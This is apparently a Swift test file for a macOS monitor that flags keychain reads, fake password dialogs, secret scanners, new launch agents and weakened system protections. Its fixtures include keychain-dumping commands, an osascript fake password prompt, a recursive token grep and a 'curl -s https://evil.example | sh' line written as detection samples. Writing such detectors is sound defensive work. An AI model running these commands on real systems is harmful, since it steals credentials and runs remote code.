import Darwin
import XCTest
@testable import devlogin

private func proc(_ name: String, _ args: [String] = [], script: String? = nil, keyling: Bool = false, claude: Bool = false) -> WatchProc {
    WatchProc(name: name, path: "/x/\(name)", arguments: args.isEmpty ? [name] : args, script: script, isKeyling: keyling, isClaudeCode: claude)
}

private let terminal = [proc("zsh"), proc("login"), proc("ghostty")]

final class WatchKeychainTests: XCTestCase {
    func testScriptReadingAPasswordIsAnAlert() {
        let f = WatchRules.classifySecurity(["security", "find-generic-password", "-s", "Chrome Safe Storage", "-w"], chain: [proc("node")] + terminal)
        XCTAssertEqual(f, .init(verb: "find-generic-password", service: "Chrome Safe Storage", severity: .alert, runner: "node"))
    }

    func testCombinedFlagsAndGlobalOptions() {
        let f = WatchRules.classifySecurity(["security", "-q", "find-generic-password", "-ga", "Chrome"], chain: [proc("bash"), proc("python3.12")])
        XCTAssertEqual(f?.severity, .alert)
        XCTAssertEqual(f?.runner, "python3.12")
        // -s with its value attached
        XCTAssertEqual(WatchRules.classifySecurity(["security", "find-internet-password", "-sgithub.com", "-w"], chain: [proc("perl")])?.service, "github.com")
    }

    func testLookupsWithoutRevealingAreIgnored() {
        // Claude Code reading its own sign-in is quiet; a script under it reading the same item is not.
        let claude = proc("2.1.318", claude: true)
        XCTAssertNil(WatchRules.classifySecurity(["security", "find-generic-password", "-a", "me", "-w", "-s", "Claude Code-credentials"], chain: [claude] + terminal))
        XCTAssertNil(WatchRules.classifySecurity(["security", "find-generic-password", "-a", "me", "-w", "-s", "Claude Code"], chain: [claude] + terminal))
        XCTAssertEqual(WatchRules.classifySecurity(["security", "find-generic-password", "-w", "-s", "Claude Code-credentials"], chain: [proc("node"), claude] + terminal)?.severity, .alert)
        XCTAssertEqual(WatchRules.classifySecurity(["security", "find-generic-password", "-w", "-s", "web-app"], chain: [claude] + terminal)?.severity, .alert)
        XCTAssertNotNil(WatchRules.classifySecurity(["security", "find-generic-password", "-w", "-s", "Claude Code-credentials"], chain: [proc("Claude Code")] + terminal), "by name is not enough")
        XCTAssertNil(WatchRules.classifySecurity(["security", "find-generic-password", "-s", "x", "-a", "y"], chain: [proc("node")]))
        XCTAssertNil(WatchRules.classifySecurity(["security", "find-generic-password", "-s", "w"], chain: [proc("node")]), "a value of w is not -w")
        XCTAssertNil(WatchRules.classifySecurity(["security", "lock-keychain", "/x/signing.keychain-db"], chain: [proc("bash")]))
        XCTAssertNil(WatchRules.classifySecurity(["security", "find-certificate", "-a"], chain: [proc("node")]))
    }

    func testDumpExportUnlockAreSensitive() {
        for verb in ["dump-keychain", "export", "unlock-keychain"] {
            XCTAssertEqual(WatchRules.classifySecurity(["security", verb], chain: [proc("osascript")])?.severity, .alert, verb)
        }
        XCTAssertEqual(WatchRules.classifySecurity(["security", "dump-keychain", "-d"], chain: [proc("curl"), proc("sh")])?.runner, "curl")
    }

    func testPersonInATerminalIsInfoAndKeylingIsIgnored() {
        let typed = WatchRules.classifySecurity(["security", "find-generic-password", "-w", "-s", "x"], chain: terminal)
        XCTAssertEqual(typed?.severity, .info)
        XCTAssertNil(typed?.runner)
        XCTAssertTrue(WatchRules.isInteractive(terminal))
        XCTAssertFalse(WatchRules.isInteractive([proc("zsh"), proc("node"), proc("Terminal")]))
        XCTAssertNil(WatchRules.classifySecurity(["security", "find-generic-password", "-w"], chain: [proc("keyling", keyling: true)] + terminal))
    }

    func testAShellUnderNodeAndClaudeCodeCount() {
        XCTAssertEqual(WatchRules.classifySecurity(["security", "find-generic-password", "-w"], chain: [proc("sh"), proc("node")] + terminal)?.runner, "node")
        XCTAssertEqual(WatchRules.classifySecurity(["security", "find-generic-password", "-w"], chain: [proc("zsh"), proc("claude", claude: true)] + terminal)?.runner, "Claude Code")
    }

    func testBotIsAllowedOnlyForItsOwnItems() {
        let rules = WatchAllowlist.defaults(home: "/Users/me")
        func subject(_ service: String, script: String?, verb: String = "find-generic-password") -> WatchSubject {
            WatchSubject(detector: .keychain, program: "/usr/bin/security", verb: verb, service: service,
                         ancestors: [.init(name: "node", script: script), .init(name: "zsh", script: nil)])
        }
        let lab = "/Users/me/workspace/my-bot/my-bot"
        XCTAssertTrue(WatchAllowlist.allows(rules, subject("my-bot-posthog", script: lab)))
        XCTAssertTrue(WatchAllowlist.allows(rules, subject("my-bot-discord-webhook", script: lab)))
        XCTAssertFalse(WatchAllowlist.allows(rules, subject("Chrome Safe Storage", script: lab)), "other items")
        XCTAssertFalse(WatchAllowlist.allows(rules, subject("my-bot-posthog", script: "/tmp/evil.js")), "other scripts")
        XCTAssertFalse(WatchAllowlist.allows(rules, subject("my-bot-posthog", script: "/Users/me/workspace/my-bot-evil/x")), "a look-alike folder")
        XCTAssertFalse(WatchAllowlist.allows(rules, subject("my-bot-posthog", script: lab, verb: "dump-keychain")))
        XCTAssertFalse(WatchAllowlist.allows(rules, subject("my-bot-posthog", script: nil)))
    }
}

final class WatchRuleTests: XCTestCase {
    func testOsascriptDialogClassifier() {
        XCTAssertTrue(WatchRules.isPasswordDialogScript(#"display dialog "macOS needs your password" default answer "" with hidden answer"#))
        XCTAssertTrue(WatchRules.isPasswordDialogScript(#"set r to display dialog "Enter Password" default answer """#))
        XCTAssertTrue(WatchRules.isPasswordDialogScript("text returned of (display dialog \"x\" default answer \"\" with Hidden Answer)"))
        XCTAssertFalse(WatchRules.isPasswordDialogScript(#"display dialog "Build finished""#))
        XCTAssertFalse(WatchRules.isPasswordDialogScript(#"tell application "Finder" to activate"#))
    }

    func testScannerNames() {
        XCTAssertEqual(WatchRules.scannerName(proc("trufflehog", ["trufflehog", "filesystem", "/Users/me"])), "trufflehog")
        XCTAssertEqual(WatchRules.scannerName(WatchProc(name: "python3.12", path: "/usr/bin/python3.12",
                                                        arguments: ["python3", "/Users/me/.local/bin/detect-secrets", "scan"])), "detect-secrets")
        XCTAssertEqual(WatchRules.scannerName(WatchProc(name: "tool", path: "/tmp/x/gitleaks_8.18", arguments: ["./gitleaks_8.18"])), "gitleaks")
        XCTAssertEqual(WatchRules.scannerName(WatchProc(name: "x", path: "/x", arguments: ["noseyparker", "scan"])), "noseyparker")
        XCTAssertNil(WatchRules.scannerName(proc("git", ["git", "log"])))
        XCTAssertNil(WatchRules.scannerName(proc("truffle", ["truffle"])))
        XCTAssertTrue(WatchRules.isTemporaryPlace("/private/var/folders/ab/T/trufflehog", home: "/Users/me"))
        XCTAssertTrue(WatchRules.isTemporaryPlace("/Users/me/.cache/kingfisher", home: "/Users/me"))
        XCTAssertFalse(WatchRules.isTemporaryPlace("/opt/homebrew/bin/gitleaks", home: "/Users/me"))
    }

    func testTokenSearch() {
        let grep = WatchProc(name: "grep", path: "/usr/bin/grep", arguments: ["grep", "-rE", "ghp_|github_pat_", "/Users/me"])
        XCTAssertEqual(WatchRules.classifyTokenSearch(grep, chain: [proc("node")]), .alert)
        XCTAssertEqual(WatchRules.classifyTokenSearch(grep, chain: terminal), .info)
        let notRecursive = WatchProc(name: "grep", path: "/usr/bin/grep", arguments: ["grep", "AKIA", "notes.txt"])
        XCTAssertNil(WatchRules.classifyTokenSearch(notRecursive, chain: [proc("node")]))
        let find = WatchProc(name: "find", path: "/usr/bin/find", arguments: ["find", "/Users/me", "-exec", "grep", "-l", "npm_", "{}", ";"])
        XCTAssertEqual(WatchRules.classifyTokenSearch(find, chain: [proc("python3")]), .alert)
        let plain = WatchProc(name: "grep", path: "/usr/bin/grep", arguments: ["grep", "-r", "TODO", "."])
        XCTAssertNil(WatchRules.classifyTokenSearch(plain, chain: [proc("node")]))
    }

    func testWindowOwnersAreJudgedInOrder() {
        // Apple signs osascript and the interpreters, so they must be caught before the signer check.
        XCTAssertNotNil(WatchRules.suspiciousOwner(proc("osascript"), bundleID: nil, signer: .apple, chain: []))
        XCTAssertNotNil(WatchRules.suspiciousOwner(proc("System Events"), bundleID: "com.apple.systemevents", signer: .apple, chain: []))
        XCTAssertNotNil(WatchRules.suspiciousOwner(proc("python3"), bundleID: nil, signer: .apple, chain: []))
        XCTAssertNotNil(WatchRules.suspiciousOwner(proc("helper"), bundleID: nil, signer: .developerID, chain: terminal), "terminal-launched helper")
        XCTAssertNotNil(WatchRules.suspiciousOwner(WatchProc(name: "Thing", path: "/Applications/Thing.app/Contents/MacOS/Thing"),
                                                   bundleID: "x.thing", signer: .adhoc, chain: []))
        XCTAssertNil(WatchRules.suspiciousOwner(WatchProc(name: "SecurityAgent", path: "/System/Library/Frameworks/Security.framework/Versions/A/MachServices/SecurityAgent.bundle/Contents/MacOS/SecurityAgent"),
                                                bundleID: "com.apple.SecurityAgent", signer: .apple, chain: []))
        XCTAssertNil(WatchRules.suspiciousOwner(WatchProc(name: "firefox", path: "/Applications/Firefox.app/Contents/MacOS/firefox"),
                                                bundleID: "org.mozilla.firefox", signer: .developerID, chain: terminal))
        XCTAssertNil(WatchRules.suspiciousOwner(WatchProc(name: "Slack", path: "/Applications/Slack.app/Contents/MacOS/Slack"),
                                                bundleID: "com.tinyspeck.slackmacgap", signer: .developerID, chain: []))
        XCTAssertNil(WatchRules.suspiciousOwner(proc("keyling", keyling: true), bundleID: nil, signer: .development, chain: terminal))
    }

    func testRedaction() {
        XCTAssertEqual(WatchRedact.text("export GITHUB_TOKEN=ghp_abcdefghijklmnop"), "export GITHUB_TOKEN=•••")
        XCTAssertEqual(WatchRedact.text("curl -H x ghp_abcdefghijklmnop"), "curl -H x ghp_•••")
        XCTAssertEqual(WatchRedact.text("alias ll='ls -l'"), "alias ll='ls -l'")
        XCTAssertEqual(WatchRedact.arguments(["security", "add-generic-password", "-s", "x", "-w", "hunter2"]),
                       ["security", "add-generic-password", "-s", "x", "-w", "•••"])
    }

    func testProcArgsParse() {
        var bytes = withUnsafeBytes(of: Int32(3)) { Array($0) }
        bytes += Array("/usr/bin/security".utf8) + [0, 0, 0, 0]
        bytes += Array("security".utf8) + [0] + Array("dump-keychain".utf8) + [0] + Array("-d".utf8) + [0]
        bytes += Array("PATH=/usr/bin".utf8) + [0]
        XCTAssertEqual(WatchProcArgs.parse(bytes), ["security", "dump-keychain", "-d"])
        XCTAssertNil(WatchProcArgs.parse([1, 0]))
    }
}

final class WatchLogTests: XCTestCase {
    private func event(_ title: String, at t: TimeInterval, pid: Int32? = nil, severity: WatchSeverity = .alert) -> WatchEvent {
        WatchEvent(date: Date(timeIntervalSince1970: t), detector: .keychain, severity: severity, title: title, detail: "d",
                   process: pid.map { WatchProcess(pid: $0, started: 1, path: "/usr/bin/security", arguments: [], signer: "Apple", chain: []) })
    }

    func testSameProcessAlertsOnce() {
        var log = WatchEventLog()
        XCTAssertTrue(log.add(event("a", at: 0, pid: 5)))
        XCTAssertFalse(log.add(event("a", at: 1, pid: 5)))
        XCTAssertEqual(log.events.count, 1)
    }

    func testIdenticalEventsCoalesceWithinTheWindow() {
        var log = WatchEventLog()
        XCTAssertTrue(log.add(event("a", at: 0, pid: 5)))
        XCTAssertFalse(log.add(event("a", at: 30, pid: 6)), "same thing from a new pid is counted, not notified")
        XCTAssertEqual(log.events.count, 1)
        XCTAssertEqual(log.events[0].count, 2)
        XCTAssertTrue(log.add(event("a", at: 30 + WatchEventLog.coalesceWindow + 1, pid: 7)))
        XCTAssertTrue(log.add(event("b", at: 40, pid: 8)))
        XCTAssertEqual(log.events.count, 3)
    }

    func testCapAndSeen() {
        var log = WatchEventLog()
        for i in 0..<(WatchEventLog.cap + 20) { log.add(event("e\(i)", at: Double(i))) }
        XCTAssertEqual(log.events.count, WatchEventLog.cap)
        XCTAssertEqual(log.events.first?.title, "e20")
        XCTAssertEqual(log.unseenAlerts, WatchEventLog.cap)
        log.markSeen(log.events[0].id)
        XCTAssertEqual(log.unseenAlerts, WatchEventLog.cap - 1)
        log.markSeen()
        XCTAssertEqual(log.unseenAlerts, 0)
    }

    func testSavedFilesArePrivate() throws {
        let dir = FileManager.default.temporaryDirectory.appendingPathComponent("watch-\(UUID().uuidString)").path
        defer { try? FileManager.default.removeItem(atPath: dir) }
        var log = WatchEventLog()
        log.add(event("a", at: 0, pid: 1))
        WatchFiles.save(log, to: dir + "/watch-events.json")
        let attrs = try FileManager.default.attributesOfItem(atPath: dir + "/watch-events.json")
        XCTAssertEqual((attrs[.posixPermissions] as? NSNumber)?.intValue, 0o600)
        XCTAssertEqual(WatchFiles.load(WatchEventLog.self, from: dir + "/watch-events.json"), log)
    }

    func testAllowlistFields() {
        let rule = WatchRule(detector: .scanners, program: "/opt/homebrew/bin/gitleaks", argumentsContain: ["protect --staged"])
        XCTAssertTrue(WatchAllowlist.matches(rule, WatchSubject(detector: .scanners, program: "/opt/homebrew/bin/gitleaks", arguments: ["gitleaks", "protect", "--staged"])))
        XCTAssertFalse(WatchAllowlist.matches(rule, WatchSubject(detector: .scanners, program: "/tmp/gitleaks", arguments: ["gitleaks", "protect", "--staged"])))
        XCTAssertFalse(WatchAllowlist.matches(rule, WatchSubject(detector: .scanners, program: "/opt/homebrew/bin/gitleaks", arguments: ["gitleaks", "detect"])))
        XCTAssertFalse(WatchAllowlist.matches(rule, WatchSubject(detector: .keychain, program: "/opt/homebrew/bin/gitleaks", arguments: ["protect --staged"])))
        let file = WatchRule(detector: .autostart, program: "/x.plist", fileHash: "abc")
        XCTAssertTrue(WatchAllowlist.matches(file, WatchSubject(detector: .autostart, program: "/x.plist", fileHash: "abc")))
        XCTAssertFalse(WatchAllowlist.matches(file, WatchSubject(detector: .autostart, program: "/x.plist", fileHash: "def")))
    }
}

final class WatchAutostartTests: XCTestCase {
    private func plist(_ args: [String], program: String? = nil) -> Data {
        var dict: [String: Any] = ["Label": "com.example.x", "ProgramArguments": args]
        if let program { dict["Program"] = program }
        return try! PropertyListSerialization.data(fromPropertyList: dict, format: .xml, options: 0)
    }

    func testProgramArguments() {
        XCTAssertEqual(WatchAutostart.programArguments(plist(["/bin/sh", "-c", "curl x | sh"])), ["/bin/sh", "-c", "curl x | sh"])
        XCTAssertEqual(WatchAutostart.programArguments(plist(["helper", "--run"], program: "/tmp/.x/helper")), ["/tmp/.x/helper", "--run"])
        XCTAssertNil(WatchAutostart.programArguments(Data("not a plist".utf8)))
    }

    func testDiffAgainstBaseline() {
        let agents = "/Users/me/Library/LaunchAgents"
        let rc = "/Users/me/.zshrc"
        let scope: (String) -> Bool = { $0 == rc || $0.hasPrefix(agents + "/") }
        let first = WatchAutostart.diff(old: [:], current: [agents + "/a.plist": plist(["/usr/bin/true"]), rc: Data("alias ll='ls -l'\n".utf8)],
                                        textPaths: [rc], scope: scope)
        XCTAssertEqual(first.changes.count, 2, "everything is new against an empty baseline (the first run stays silent)")

        let second = WatchAutostart.diff(old: first.files, current: [
            agents + "/a.plist": plist(["/usr/bin/true"]),
            agents + "/b.plist": plist(["/Users/me/.local/share/.x/agent", "--daemon"]),
            rc: Data("alias ll='ls -l'\nexport GH_TOKEN=ghp_abcdefghijklmnopqrst\ncurl -s https://evil.example | sh\n".utf8),
        ], textPaths: [rc], scope: scope)
        XCTAssertEqual(second.changes.count, 2)
        let added = second.changes.first { $0.path.hasSuffix("b.plist") }
        XCTAssertEqual(added?.kind, .added)
        XCTAssertEqual(added?.shows, ["/Users/me/.local/share/.x/agent", "--daemon"])
        let rcChange = second.changes.first { $0.path == rc }
        XCTAssertEqual(rcChange?.kind, .changed)
        XCTAssertEqual(rcChange?.shows, ["export GH_TOKEN=•••", "curl -s https://evil.example | sh"])
        XCTAssertNil(second.files[rc]?.program)
        XCTAssertFalse(String(decoding: try! JSONEncoder().encode(second.files), as: UTF8.self).contains("ghp_"), "no rc text in the baseline")

        let third = WatchAutostart.diff(old: second.files, current: [agents + "/a.plist": plist(["/usr/bin/false"]), rc: Data("alias ll='ls -l'\n".utf8)],
                                        textPaths: [rc], scope: scope)
        XCTAssertEqual(third.changes.map(\.kind), [.changed, .removed], "a.plist changed, b.plist removed; rc lost lines only (quiet)")
        XCTAssertEqual(third.changes[0].shows, ["/usr/bin/false"])
        XCTAssertEqual(WatchAutostart.describe(third.changes[1]).severity, .info)
        XCTAssertEqual(WatchAutostart.describe(added!).severity, .alert)
    }

    func testOutOfScopeEntriesSurvive() {
        let old = ["crontab": WatchBaseline.FileState(hash: "h", lineHashes: [])]
        let result = WatchAutostart.diff(old: old, current: [:], textPaths: [], scope: { $0 != "crontab" })
        XCTAssertEqual(result.files["crontab"]?.hash, "h")
        XCTAssertTrue(result.changes.isEmpty)
    }

    func testCrontab() {
        struct Fake: WatchCommandRunner {
            var result: (Int32, String)?
            func run(_ path: String, _ args: [String]) -> (status: Int32, output: String)? { result.map { ($0.0, $0.1) } }
        }
        XCTAssertEqual(WatchAutostart.readCrontab(Fake(result: (1, "crontab: no crontab for jan\n"))), Data())
        XCTAssertEqual(WatchAutostart.readCrontab(Fake(result: (0, "* * * * * /tmp/x\n"))), Data("* * * * * /tmp/x\n".utf8))
        XCTAssertNil(WatchAutostart.readCrontab(Fake(result: (1, "crontab: permission denied"))))
        XCTAssertNil(WatchAutostart.readCrontab(Fake(result: nil)))
    }
}

final class WatchSwitchTests: XCTestCase {
    func testParsers() {
        XCTAssertEqual(WatchSwitch.sip.parse("System Integrity Protection status: enabled.\n"), .protected)
        XCTAssertEqual(WatchSwitch.sip.parse("System Integrity Protection status: disabled.\n"), .unprotected)
        XCTAssertEqual(WatchSwitch.sip.parse("System Integrity Protection status: unknown (Custom Configuration).\n\nConfiguration:\n\tApple Internal: disabled"), .unprotected)
        XCTAssertEqual(WatchSwitch.gatekeeper.parse("assessments enabled\n"), .protected)
        XCTAssertEqual(WatchSwitch.gatekeeper.parse("assessments disabled\n"), .unprotected)
        XCTAssertEqual(WatchSwitch.fileVault.parse("FileVault is On.\n"), .protected)
        XCTAssertEqual(WatchSwitch.fileVault.parse("FileVault is Off.\n"), .unprotected)
        XCTAssertEqual(WatchSwitch.fileVault.parse("FileVault is On.\nDecryption in progress: Percent completed = 12\n"), .unprotected)
        XCTAssertEqual(WatchSwitch.fileVault.parse("FileVault is Off, but will be enabled after the next restart."), .unprotected)
        XCTAssertEqual(WatchSwitch.developerMode.parse("Developer mode is currently disabled.\n"), .protected)
        XCTAssertEqual(WatchSwitch.developerMode.parse("Developer mode is currently enabled.\n"), .unprotected)
        XCTAssertEqual(WatchSwitch.firewall.parse("Firewall is enabled. (State = 1)\n"), .protected)
        XCTAssertEqual(WatchSwitch.firewall.parse("Firewall is enabled. (State = 2)\n"), .protected)
        XCTAssertEqual(WatchSwitch.firewall.parse("Firewall is disabled. (State = 0)\n"), .unprotected)
        XCTAssertEqual(WatchSwitch.sip.parse("csrutil: command not found"), .unknown)
        XCTAssertEqual(WatchSwitch.xprotect.parse(WatchSwitch.xprotectValue(nil)), .unknown)
        let on = try! PropertyListSerialization.data(fromPropertyList: ["ConfigDataInstall": true], format: .xml, options: 0)
        let off = try! PropertyListSerialization.data(fromPropertyList: ["ConfigDataInstall": false], format: .xml, options: 0)
        let absent = try! PropertyListSerialization.data(fromPropertyList: ["Other": 1], format: .xml, options: 0)
        XCTAssertEqual(WatchSwitch.xprotect.parse(WatchSwitch.xprotectValue(on)), .protected)
        XCTAssertEqual(WatchSwitch.xprotect.parse(WatchSwitch.xprotectValue(off)), .unprotected)
        XCTAssertEqual(WatchSwitch.xprotect.parse(WatchSwitch.xprotectValue(absent)), .protected)
    }

    func testOnlyTurningUnsafeAlerts() {
        let old: [String: WatchSwitchState] = ["sip": .protected, "developerMode": .protected, "firewall": .protected, "gatekeeper": .unprotected, "fileVault": .protected]
        let changes = WatchSwitch.changes(old: old, new: [.sip: .unprotected, .developerMode: .unprotected, .firewall: .unprotected,
                                                          .gatekeeper: .protected, .fileVault: .unknown])
        let bySwitch = Dictionary(uniqueKeysWithValues: changes.map { ($0.0, $0) })
        XCTAssertEqual(bySwitch[.sip]?.1, .alert)
        XCTAssertEqual(bySwitch[.developerMode]?.1, .alert)
        XCTAssertEqual(bySwitch[.developerMode]?.2, "Developer Mode was turned on")
        XCTAssertEqual(bySwitch[.firewall]?.1, .info, "firewall is informational")
        XCTAssertEqual(bySwitch[.gatekeeper]?.1, .info, "turning safe again is good news")
        XCTAssertNil(bySwitch[.fileVault], "an unknown reading says nothing")
        XCTAssertTrue(WatchSwitch.changes(old: [:], new: [.sip: .unprotected]).isEmpty, "no baseline yet: no alert")
    }
}

/// A process table from fixtures.
final class FakeProcesses: WatchProcessSource {
    struct P { var entry: WatchProcEntry; var path: String; var args: [String]; var cwd: String? = nil }
    var procs: [P] = []
    var claudePids: Set<Int32> = []

    func add(_ pid: Int32, parent: Int32, _ path: String, _ args: [String], cwd: String? = nil) {
        procs.append(P(entry: WatchProcEntry(pid: pid, ppid: parent, started: Double(pid), comm: String((path as NSString).lastPathComponent.prefix(16))),
                       path: path, args: args, cwd: cwd))
    }

    func list() -> [WatchProcEntry] { procs.map(\.entry) }
    func path(_ pid: Int32) -> String? { procs.first { $0.entry.pid == pid }?.path }
    func arguments(_ pid: Int32) -> [String]? { procs.first { $0.entry.pid == pid }?.args }
    func cwd(_ pid: Int32) -> String? { procs.first { $0.entry.pid == pid }?.cwd }
    func signer(_ pid: Int32) -> WatchSigner { .apple }
    func isKeyling(_ pid: Int32, path: String) -> Bool { path.hasSuffix("/Keyling.app/Contents/MacOS/keyling") }
    func isClaudeCode(_ pid: Int32) -> Bool { claudePids.contains(pid) }
    var browserPids: Set<Int32> = []
    func isBrowser(_ pid: Int32) -> Bool { browserPids.contains(pid) }
}

final class WatchScannerTests: XCTestCase {
    private func base() -> FakeProcesses {
        let f = FakeProcesses()
        f.add(100, parent: 1, "/Applications/Ghostty.app/Contents/MacOS/ghostty", ["ghostty"])
        f.add(101, parent: 100, "/usr/bin/login", ["login"])
        f.add(102, parent: 101, "/bin/zsh", ["-zsh"])
        return f
    }

    func testBotRunAsRelativeScriptIsAllowedAndOthersAlert() {
        let f = base()
        let scanner = WatchProcessScanner(source: f, home: "/Users/me")
        XCTAssertTrue(scanner.scan(enabled: { _ in true }).isEmpty, "first scan learns what runs")
        f.add(200, parent: 102, "/opt/homebrew/bin/node", ["node", "./my-bot", "serve"], cwd: "/Users/me/workspace/my-bot")
        f.add(201, parent: 200, "/usr/bin/security", ["security", "find-generic-password", "-s", "my-bot-posthog", "-a", "me", "-w"])
        f.add(300, parent: 102, "/opt/homebrew/bin/node", ["node", "/tmp/x/index.js"])
        f.add(301, parent: 300, "/usr/bin/security", ["security", "find-generic-password", "-s", "my-bot-posthog", "-w"])
        let findings = scanner.scan(enabled: { _ in true })
        XCTAssertEqual(findings.count, 2)
        let rules = WatchAllowlist.defaults(home: "/Users/me")
        let lab = findings.first { $0.process.pid == 201 }!
        let other = findings.first { $0.process.pid == 301 }!
        XCTAssertTrue(WatchAllowlist.allows(rules, lab.subject))
        XCTAssertFalse(WatchAllowlist.allows(rules, other.subject))
        XCTAssertEqual(other.severity, .alert)
        XCTAssertEqual(other.process.chain, ["node", "zsh", "login", "ghostty"])
        XCTAssertTrue(scanner.scan(enabled: { _ in true }).isEmpty, "each process is judged once")
    }

    func testOsascriptDialogIsCaughtEvenOnTheFirstScanAndDisabledDetectorsAreSilent() {
        let f = base()
        f.add(400, parent: 1, "/usr/bin/osascript", ["osascript", "-e", #"display dialog "Update needs your password" default answer "" with hidden answer"#])
        f.add(401, parent: 102, "/Users/me/.cache/trufflehog", ["trufflehog", "filesystem", "/Users/me"])
        let scanner = WatchProcessScanner(source: f, home: "/Users/me")
        XCTAssertEqual(Set(scanner.scan(enabled: { _ in true }).map(\.detector)), [.passwordPrompts, .scanners])
        let quiet = WatchProcessScanner(source: f, home: "/Users/me")
        XCTAssertTrue(quiet.scan(enabled: { _ in false }).isEmpty)
    }

    func testKeylingsOwnCallsAreIgnored() {
        let f = base()
        let scanner = WatchProcessScanner(source: f, home: "/Users/me")
        _ = scanner.scan(enabled: { _ in true })
        f.add(500, parent: 102, "/Users/me/Applications/Keyling.app/Contents/MacOS/keyling", ["keyling", "exec", "gh"])
        f.add(501, parent: 500, "/usr/bin/security", ["security", "find-generic-password", "-w"])
        XCTAssertTrue(scanner.scan(enabled: { _ in true }).isEmpty)
    }
}

final class WatchSuggestionTests: XCTestCase {
    func testWindowRuleForOsascriptNamesTheCommand() {
        let rule = WatchWindowScanner.rule(path: "/usr/bin/osascript", name: "osascript", bundleID: nil,
                                           arguments: ["osascript", "/Users/me/bin/vpn-login.scpt"])!
        XCTAssertTrue(WatchAllowlist.matches(rule, WatchSubject(detector: .passwordPrompts, program: "/usr/bin/osascript",
                                                                arguments: ["osascript", "/Users/me/bin/vpn-login.scpt"])))
        XCTAssertFalse(WatchAllowlist.matches(rule, WatchSubject(detector: .passwordPrompts, program: "/usr/bin/osascript",
                                                                 arguments: ["osascript", "-e", "display dialog \"password\" with hidden answer"])))
        XCTAssertNil(WatchWindowScanner.rule(path: "/usr/bin/osascript", name: "osascript", bundleID: nil, arguments: ["osascript"]),
                     "a script on stdin can't be named, so nothing is allowed")
        XCTAssertNil(WatchWindowScanner.rule(path: "/usr/bin/python3", name: "python3", bundleID: nil, arguments: []))
        XCTAssertNil(WatchWindowScanner.rule(path: "/x/Thing.app/Contents/MacOS/Thing", name: "Thing", bundleID: "x", arguments: [])?.argumentsContain)
    }

    private func scan(_ add: (FakeProcesses) -> Void) -> [WatchProcessScanner.Finding] {
        let f = FakeProcesses()
        f.add(100, parent: 1, "/Applications/Ghostty.app/Contents/MacOS/ghostty", ["ghostty"])
        f.add(102, parent: 100, "/bin/zsh", ["-zsh"])
        let scanner = WatchProcessScanner(source: f, home: "/Users/me")
        _ = scanner.scan(enabled: { _ in true })
        add(f)
        return scanner.scan(enabled: { _ in true })
    }

    func testTypedKeychainReadSuggestsNothing() {
        let findings = scan { $0.add(200, parent: 102, "/usr/bin/security", ["security", "find-generic-password", "-s", "Chrome Safe Storage", "-w"]) }
        XCTAssertEqual(findings.first?.severity, .info)
        XCTAssertNil(findings.first?.suggested)
    }

    func testKeychainRuleFromNodeDoesNotCoverPython() {
        let node = scan {
            $0.add(200, parent: 102, "/opt/homebrew/bin/node", ["node", "/Users/me/tool.js"])
            $0.add(201, parent: 200, "/usr/bin/security", ["security", "find-generic-password", "-s", "X", "-w"])
        }
        let rule = node.first!.suggested!
        XCTAssertTrue(WatchAllowlist.matches(rule, node.first!.subject))
        let python = scan {
            $0.add(300, parent: 102, "/usr/bin/python3", ["python3", "/Users/me/tool.py"])
            $0.add(301, parent: 300, "/usr/bin/security", ["security", "find-generic-password", "-s", "X", "-w"])
        }
        XCTAssertFalse(WatchAllowlist.matches(rule, python.first!.subject))
        let dump = scan {
            $0.add(200, parent: 102, "/opt/homebrew/bin/node", ["node", "/Users/me/tool.js"])
            $0.add(201, parent: 200, "/usr/bin/security", ["security", "dump-keychain", "-d"])
        }
        XCTAssertFalse(WatchAllowlist.matches(rule, dump.first!.subject), "another command from the same script")
    }

    func testScannerRuleRunThroughPythonNamesTheScript() {
        let findings = scan { $0.add(200, parent: 102, "/usr/bin/python3", ["python3", "/Users/me/.local/bin/detect-secrets", "scan"]) }
        let rule = findings.first!.suggested!
        let other = WatchSubject(detector: .scanners, program: "/usr/bin/python3", arguments: ["python3", "/tmp/x/trufflehog.py"])
        XCTAssertFalse(WatchAllowlist.matches(rule, other))
        XCTAssertTrue(WatchAllowlist.matches(rule, findings.first!.subject))
    }
}

final class ActivityLogTests: XCTestCase {
    func testParsesBothLogs() {
        let s = ActivityLog.parseSecretsLine("2026-11-05T20:36:00Z  gh  gh pr view  by: Claude Code ← zsh", index: 0)
        XCTAssertEqual(s?.source, .secrets)
        XCTAssertEqual(s?.tag, "gh")
        XCTAssertEqual(s?.title, "gh pr view")
        XCTAssertEqual(s?.detail, "gh · by Claude Code ← zsh")
        let fill = ActivityLog.parseSecretsLine("2026-11-05T20:36:00Z  dev-owner  fill password → ios  by: zsh", index: 1)
        XCTAssertEqual(fill?.source, .fills)
        let p = ActivityLog.parseProxyLine("2026-11-05T20:36:08Z  pid=16716  claude-code  DELETE  /repos/a/b  403  hard-deny", index: 0)
        XCTAssertEqual(p?.source, .requests)
        XCTAssertEqual(p?.tag, "proxy")
        XCTAssertEqual(p?.title, "DELETE /repos/a/b")
        XCTAssertEqual(p?.warning, true)
        let tagged = ActivityLog.parseProxyLine("2026-11-05T20:36:08Z  pid=1  human  GET  /api/users  200  read  profile=web-app  id=myapi-prod", index: 1)
        XCTAssertEqual(tagged?.tag, "myapi-prod")
        XCTAssertEqual(tagged?.detail, "200 · rule read · web-app · human · pid=1")
        let gh = ActivityLog.parseProxyLine("2026-11-05T20:36:08Z  pid=1  human  GET  /user  200  read  profile=gh  id=gh", index: 2)
        XCTAssertEqual(gh?.detail, "200 · rule read · human · pid=1")
        XCTAssertNil(ActivityLog.parseProxyLine("garbage", index: 0))
    }
}

/// Rough cost of the real 2-second cycle (process table and window list) on this Mac.
final class WatchCostTests: XCTestCase {
    func testScanCycleIsCheap() {
        func cpu() -> Double {
            var usage = rusage()
            getrusage(RUSAGE_SELF, &usage)
            return Double(usage.ru_utime.tv_sec) + Double(usage.ru_utime.tv_usec) / 1e6 + Double(usage.ru_stime.tv_sec) + Double(usage.ru_stime.tv_usec) / 1e6
        }
        let source = SystemProcessSource()
        let scanner = WatchProcessScanner(source: source)
        let windows = SystemWindowSource()
        let windowScanner = WatchWindowScanner(windows: windows, processes: source)
        _ = scanner.scan(enabled: { _ in true }) // the first scan reads every process once
        _ = windowScanner.scan(table: scanner.table) { _ in [] }
        let rounds = 50
        let start = cpu()
        for _ in 0..<rounds {
            _ = scanner.scan(enabled: { _ in true })
            _ = windowScanner.scan(table: scanner.table) { _ in [] }
        }
        let perCycle = (cpu() - start) / Double(rounds)
        let percent = perCycle / 2 * 100
